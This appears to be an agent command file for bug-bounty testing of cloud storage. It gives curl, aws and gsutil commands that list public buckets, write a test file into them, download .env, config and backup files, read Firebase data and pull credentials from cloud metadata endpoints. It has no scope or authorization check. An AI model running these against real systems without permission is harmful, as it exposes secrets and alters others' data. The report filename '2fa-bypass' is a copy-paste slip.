# Cloud Misconfig — Cloud Storage & Service Misconfiguration

Target: $ARGUMENTS

Execute a full cloud misconfiguration assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/2fa-bypass.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find cloud storage references:
```bash
# Search JS files for bucket/blob/storage URLs:
curl -s https://target.com/app.js | grep -oE 's3\.amazonaws\.com/[^"'"'"' ]+|[a-z0-9-]+\.s3\.amazonaws\.com|[a-z0-9-]+\.s3\.[a-z0-9-]+\.amazonaws\.com|blob\.core\.windows\.net/[^"'"'"' ]+|storage\.googleapis\.com/[^"'"'"' ]+' | sort -u

# Check HTML source:
curl -s https://target.com | grep -oE 's3\.amazonaws\.com/[^"'"'"' ]+|[a-z0-9-]+\.s3[^"'"'"' ]+'
```

Common bucket naming patterns to probe:
```
{target}-assets, {target}-uploads, {target}-static, {target}-media,
{target}-backup, {target}-dev, {target}-staging, {target}-prod,
{target}-data, {target}-files, {target}-public, {target}-private,
{target}-logs, {target}-bucket
```

---

## Phase 3 — Attack

### S3 Bucket Tests

**List bucket contents (public read):**
```bash
# Direct HTTP access:
curl -s "https://{bucket-name}.s3.amazonaws.com/" | grep -oE '<Key>[^<]+</Key>'
curl -s "https://s3.amazonaws.com/{bucket-name}/?list-type=2" | grep -oE '<Key>[^<]+</Key>'

# Using AWS CLI (no credentials = anonymous):
aws s3 ls s3://{bucket-name}/ --no-sign-request 2>&1
```

**Write to bucket (public write):**
```bash
echo "test" > /tmp/test.txt
aws s3 cp /tmp/test.txt s3://{bucket-name}/test_security.txt --no-sign-request 2>&1
# If succeeds = public write access
```

**Read sensitive files:**
```bash
aws s3 cp s3://{bucket-name}/.env /tmp/.env --no-sign-request 2>&1
aws s3 cp s3://{bucket-name}/config.json /tmp/config.json --no-sign-request 2>&1
aws s3 cp s3://{bucket-name}/backup.zip /tmp/backup.zip --no-sign-request 2>&1
```

**Check ACL:**
```bash
curl -s "https://{bucket-name}.s3.amazonaws.com/?acl"
```

### Azure Blob Storage Tests
```bash
# List containers (if $web or public container):
curl -s "https://{account}.blob.core.windows.net/{container}?restype=container&comp=list"

# Access specific blob:
curl -s "https://{account}.blob.core.windows.net/{container}/config.json"
```

### GCP Cloud Storage Tests
```bash
curl -s "https://storage.googleapis.com/{bucket}/"
curl -s "https://{bucket}.storage.googleapis.com/"
gsutil ls gs://{bucket}/ 2>&1
gsutil cat gs://{bucket}/.env 2>&1
```

### Firebase Database Tests
```bash
# If Firebase URL found in JS:
curl -s "https://{project}.firebaseio.com/.json"
curl -s "https://{project}.firebaseio.com/users.json"
# 200 with data = public read access
```

### Exposed Cloud Metadata (if SSRF found)
```bash
# AWS:
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
# GCP:
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```

### Exposed .env / Config Files
```bash
for file in .env .env.local .env.production config.json credentials.json service-account.json; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/$file")
  echo "$code $file"
done
```

---

## Phase 4 — Confirm

Confirmed if:
- Bucket/container lists contents without authentication
- Sensitive files accessible (credentials, config, backups)
- Write access to storage bucket
- Firebase database readable without auth

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Cloud Misconfigurations on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Cloud Misconfiguration — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Resource type, what was accessible, what data was found}

## Vulnerable Resource
{S3 bucket URL / Firebase URL / blob URL}

## Proof of Concept

### Command
```bash
{exact aws/curl/gsutil command}
```

### Response Evidence
```
{bucket contents / file contents / write confirmation}
```

## Files / Data Accessed
{List of sensitive files found or data types exposed}

## Impact
{Concrete — "S3 bucket exposes database backups containing all user PII and hashed passwords" / "Public write access allows arbitrary file upload to CDN"}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Set bucket/container to private. Remove public ACLs. Enable bucket logging. Use signed URLs for legitimate public access. Rotate any credentials found.
```

---

## Phase 6 — Self-Update

Append new confirmed cloud misconfig patterns to C:\Users\Harikrishna_Valugond\.claude\commands\cloud-misconfig.md.
